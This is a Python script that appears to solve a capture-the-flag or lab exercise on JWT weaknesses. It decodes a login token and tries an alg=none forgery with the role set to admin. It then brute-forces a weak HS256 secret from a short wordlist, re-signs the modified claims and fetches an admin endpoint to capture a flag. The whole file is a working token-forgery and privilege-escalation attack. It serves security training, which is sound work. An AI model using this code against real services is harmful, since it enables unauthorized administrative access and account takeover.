"""27 JWT: inspect, try alg=none, then crack a weak HS256 secret offline and re-sign."""
import base64
import hashlib
import hmac
import json
import requests
from common import BASE, step, show, find_flag, done


def b64url_dec(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64url_enc(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


tok = requests.post(f"{BASE}/jwt/login").json()["token"]
show("token", tok)
h, p, sig = tok.split(".")
step("Decode header and payload (they are only base64url, not encrypted)")
show("header", json.loads(b64url_dec(h)))
show("payload", json.loads(b64url_dec(p)))

claims = json.loads(b64url_dec(p))
claims["role"] = "admin"

step("Attempt 1: alg=none, empty signature")
none_header = b64url_enc(json.dumps({"alg": "none", "typ": "JWT"}).encode())
none_tok = f"{none_header}.{b64url_enc(json.dumps(claims).encode())}."
r = requests.get(f"{BASE}/jwt/admin", headers={"Authorization": f"Bearer {none_tok}"})
show("alg=none", f"{r.status_code} {r.text.strip()}")

step("Attempt 2: crack the HMAC secret offline with a wordlist")
WORDS = ["secret", "password", "123456", "jwt", "changeme", "admin", "letmein", "sunshine", "qwerty"]
signing_input = f"{h}.{p}".encode()
secret = None
for w in WORDS:
    if hmac.compare_digest(b64url_enc(hmac.new(w.encode(), signing_input, hashlib.sha256).digest()), sig):
        secret = w
        break
show("secret", secret)

step("Re-sign the modified payload with the cracked secret")
new_p = b64url_enc(json.dumps(claims, separators=(",", ":")).encode())
new_sig = b64url_enc(hmac.new(secret.encode(), f"{h}.{new_p}".encode(), hashlib.sha256).digest())
forged = f"{h}.{new_p}.{new_sig}"
r = requests.get(f"{BASE}/jwt/admin", headers={"Authorization": f"Bearer {forged}"})
show("forged", f"{r.status_code} {r.text.strip()}")
done(find_flag(r.text))
